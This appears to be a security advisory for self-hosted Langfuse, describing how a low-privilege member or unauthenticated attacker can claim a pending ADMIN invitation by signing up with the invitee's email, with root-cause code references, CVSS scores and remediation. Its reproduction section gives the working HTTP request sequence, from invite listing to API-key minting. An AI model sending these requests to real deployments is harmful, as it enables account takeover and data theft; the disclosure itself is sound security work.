# Pending invitation takeover in Langfuse: any organization member can claim an invite and gain the invited role without proving email ownership

## Summary

Langfuse accepts a new email/password account for any address (email verification is off by default) and, during account creation, automatically accepts every pending organization invitation whose `email` matches the new account's address. Acceptance uses only the email string as the authorization factor: there is no invitation token, nonce, or mailbox proof. In addition, `members.allInvitesFromOrg` is gated only by `organizationMembers:read`, which the built-in `MEMBER` role holds, so every ordinary member can list pending invitations with the invitee's email address and the role being granted.

A low-privilege `MEMBER` can therefore observe a pending `ADMIN` invitation for a colleague who has not signed up, create an account with that colleague's email through the unauthenticated signup endpoint, and receive the invited `ADMIN` role. The claimed account can then update organization settings, create project API keys (full secret returned), read/modify prompts, datasets, traces and scores, and manage organization members. An unauthenticated attacker who already knows an invited address can perform the same claim without any account.

Reproduced end-to-end against the official `langfuse/langfuse:4.94.0` image started from the official `docker-compose.yml` with default configuration.

## Affected versions

- Tested: `docker.langfuse.com/langfuse/langfuse:4.94.0`, release tag `v4.94.0` (peeled commit `bbe595ec7c819710bf4e6430ee839fdfa8eaf3b9`). Every response carried `x-build-id: bbe595ec7c819710bf4e6430ee839fdfa8eaf3b9`, confirming the running build.
- Still present on `main` at commit `3f5a1bec99be5aadb5b46d95e91bd380faf77052` (2026-12-04); all code paths and line numbers below are identical at the tag and on `main`.
- Self-hosted deployments without additional configuration. The defaults that matter are `AUTH_EMAIL_VERIFICATION_REQUIRED=false` (`web/src/env.mjs:292-294`) and signup enabled (`NEXT_PUBLIC_SIGN_UP_DISABLED=false`, `web/src/env.mjs:948`). The official compose file sets neither variable.

## Root cause

1. Direct signup is only blocked when email verification is explicitly required. `POST /api/auth/signup` checks `isEmailVerificationRequired()` and otherwise creates the account (`web/src/features/auth-credentials/server/signupApiHandler.ts:87-94`, `:127`). The default is `false`.
2. Account creation immediately runs invitation processing: `createUserEmailPassword` creates the user and calls `createProjectMembershipsOnSignup(newUser, { userWasJustCreated: true })` (`web/src/features/auth-credentials/lib/credentialsServerUtils.ts:64-75`).
3. Acceptance is keyed only on the email address. `processMembershipInvitations(email, userId)` runs `prisma.membershipInvitation.findMany({ where: { email: email.toLowerCase() } })` (`web/src/features/auth/lib/createProjectMembershipsOnSignup.ts:181-183`, `:306-311`), then `acceptInvitation` creates the organization membership with `invitation.orgRole` and, if present, the project membership with `invitation.projectRole` (`:364-382`). No token, nonce, or mailbox proof is checked.
4. Any `MEMBER` can read pending invitations. `allInvitesFromOrg` only checks `organizationMembers:read` (`web/src/features/rbac/server/allInvitesRoutes.ts:90-98`), and `getInvites` returns the full invitation record including `email`, `orgRole`, `projectId`, `projectRole` and inviter (`:60-85`). `MEMBER` holds `organizationMembers:read` in `packages/shared/src/features/rbac/organizationAccessRights.ts:78-84`.

Combining (4) with (1)-(3): a member learns an unclaimed invitee address and role and claims it before the legitimate invitee registers. The signup endpoint itself needs no authentication.

## Preconditions

- Default self-hosted configuration (email verification off, signup on).
- A pending invitation for an address that has not yet registered. This is the normal onboarding state: `members.create` stores an invitation and sends an email; the invitee has no account until they accept.
- Member-to-admin variant: the attacker holds any `MEMBER` account in the same organization.
- Unauthenticated variant: the attacker knows or guesses the invited address; no account or session is required.

## Steps to reproduce

Requests were sent to the official v4.94.0 image at `http://127.0.0.1:18630` (container port 3000) with the stock compose configuration. Session cookies are disposable test artifacts and are omitted.

### 1. An administrator invites an address with no account

```http
POST /api/trpc/members.create?batch=1 HTTP/1.1
Host: 127.0.0.1:18630
Cookie: next-auth.session-token=<administrator session>
Content-Type: application/json

{"0":{"json":{"orgId":"org-r1","emails":["victim4-r1@example.com"],"orgRole":"ADMIN"}}}
```

Response `HTTP/1.1 200 OK`, body 112 bytes:

```json
[{"result":{"data":{"json":{"invited":["victim4-r1@example.com"],"added":[],"addedToProject":[],"failed":[]}}}}]
```

### 2. An ordinary MEMBER lists the pending invitation

```http
GET /api/trpc/members.allInvitesFromOrg?batch=1&input=%7B%220%22%3A%7B%22json%22%3A%7B%22orgId%22%3A%22org-r1%22%2C%22limit%22%3A20%2C%22page%22%3A0%7D%7D%7D HTTP/1.1
Host: 127.0.0.1:18630
Cookie: next-auth.session-token=<MEMBER session>
Accept: application/json
```

Response `HTTP/1.1 200 OK`, body 459 bytes (trimmed):

```json
[{"result":{"data":{"json":{"invitations":[{"id":"cmxbvxvgp000js6074u5q0lth","email":"victim4-r1@example.com","orgId":"org-r1","orgRole":"ADMIN","projectId":null,"projectRole":null,"invitedByUserId":"cmxbvcj720000o807oacldsbj","createdAt":"2026-12-06T13:36:43.658Z","updatedAt":"2026-12-06T13:36:43.658Z","invitedByUser":{"name":"r1","image":null}}],"totalCount":1}}}]
```

The caller was a `MEMBER`, not an administrator. The invitee address and the `ADMIN` role are disclosed.

### 3. Unauthenticated signup with the invited address

```http
POST /api/auth/signup HTTP/1.1
Host: 127.0.0.1:18630
Content-Type: application/json

{"name":"Eve4","email":"victim4-r1@example.com","password":"<attacker-chosen>"}
```

Response `HTTP/1.1 200 OK`, body 26 bytes:

```json
{"message":"User created"}
```

No invitation token, no email OTP, and no session are presented.

### 4. Log in and observe the invited ADMIN role

`POST /api/auth/callback/credentials` returns `302`; `GET /api/auth/session` returns `HTTP/1.1 200 OK` with a 3687-byte body:

```json
"policies":[[{"id":"system/ADMIN:organization","roleId":"system/ADMIN","tenantId":"organization/org-r1","actions":["organizationSettings:read","projects:create","projects:transfer_org","organization:update","organizationLlmApiKeys:read","organizationLlmApiKeys:CUD","organizationModels:read","organizationModels:CUD","organizationMembers:CUD","organizationMembers:read","organizationUsage:read","projects:read"],"resources":["organization/org-r1"]},{"id":"system/ADMIN:project","roleId":"system/ADMIN","actions":["apiKeys:CUD","apiKeys:read","datasets:CUD","datasets:read","media:create","media:read","prompts:CUD","prompts:read","scores:delete","scores:read","scores:save","sessions:read","traces:create","traces:delete","traces:read"],"resources":["project/*"]}]]
```

The account was created seconds earlier with an attacker-chosen password and never received or opened the invitation email, yet holds the invited `ADMIN` role.

### 5. The claimed account performs an administrator-only mutation

```http
POST /api/trpc/organizations.update?batch=1 HTTP/1.1
Host: 127.0.0.1:18630
Cookie: next-auth.session-token=<new account session>
Content-Type: application/json

{"0":{"json":{"orgId":"org-r1","name":"r1org-esc-ok"}}}
```

Response `HTTP/1.1 200 OK`, body 35 bytes:

```json
[{"result":{"data":{"json":true}}}]
```

### 6. The claimed account mints a project API key with the full secret

```http
POST /api/trpc/projectApiKeys.create?batch=1 HTTP/1.1
Host: 127.0.0.1:18630
Cookie: next-auth.session-token=<new account session>
Content-Type: application/json

{"0":{"json":{"projectId":"proj-r1","name":"claimed-admin-key"}}}
```

Response `HTTP/1.1 200 OK`, body 321 bytes:

```json
[{"result":{"data":{"json":{"id":"cmxbvzk35000qs6073cz1gy9w","note":"claimed-admin-key","publicKey":"pk-lf-e581473a-b9d4-48c0-8a67-adf49ae1ea5a","displaySecretKey":"sk-lf-...4b71","secretKey":"sk-lf-f47f0fdd-c80a-4c41-9127-4bc371654b71"}}}}]
```

The full project secret key is returned and can be used with the project public API.

## Impact

- Any `MEMBER` escalates to the role of any pending invitation, including `ADMIN`, without administrator action beyond the invitation already sent.
- The claimed `ADMIN` can change organization settings, manage members and groups, transfer projects, mint project API keys with full secrets, and read/modify/delete prompts, datasets, traces, scores and sessions.
- If a pending invitation carries a project role, the claimed account receives that project role as well.
- An unauthenticated attacker who knows an invited address can perform steps 3-6 directly.
- No mailbox access, invitation link, or token is required; the only trace is an ordinary signup and membership acceptance.

## CVSS

Member-to-admin variant (demonstrated): `CVSS:3.1/AV:N/AC:L/PR:L/UI:N/S:U/C:H/I:H/A:N` — 8.1 (High).

Unauthenticated variant when the invited address is known: `CVSS:3.1/AV:N/AC:H/PR:N/UI:N/S:U/C:H/I:H/A:N` — 7.4 (High).

## Deduplication

No published Langfuse advisory, CVE, or security commit describes this flow. Checked: GHSA-pvq7-vvfj-p98x/CVE-2026-24055 (unauthenticated Slack OAuth install), GHSA-w9pw-c549-5m6w/CVE-2025-65107 (SSO CSRF), GHSA-x63j-8x93-j642/CVE-2026-134835 (GitHub Enterprise SSO SSRF), GHSA-2524-j966-gfgh/CVE-2026-41487 (LLM connection baseUrl), CVE-2025-64504 (cross-organization member/invitation list enumeration). None covers invitation acceptance or email ownership; CVE-2025-64504 concerns a different endpoint (`members.allInvitesFromProject`) and a cross-organization `orgId` trust issue fixed in 3.124.1. PR #7219 proposes invitation-only signup but is unmerged and does not bind acceptance to a token or verified mailbox. Code is unchanged between `v4.94.0` (`bbe595e`) and `main` (`3f5a1be`).

## Remediation

1. Do not accept invitations based solely on an email string. Generate a 256-bit single-use invitation token, store only its hash, bind it to email/org/project/role, and require it at acceptance. Invalidate on use, expiry, or revocation.
2. Until tokenized invites exist, require mailbox proof before accepting: enforce the email OTP flow (`AUTH_EMAIL_VERIFICATION_REQUIRED=true`) or SSO for the invited address; do not let `/api/auth/signup` with an invited address auto-accept invitations.
3. Restrict `members.allInvitesFromOrg` (and the project variant) to roles with `organizationMembers:CUD`, or mask invitee address/role for `MEMBER`/`VIEWER`.
4. Treat pending invitations as secrets: one-time claim, short expiry, notify inviter/admins on acceptance, audit creation and acceptance.
5. Alert when an invitation is accepted by an account created after the invitation, especially from a different network.
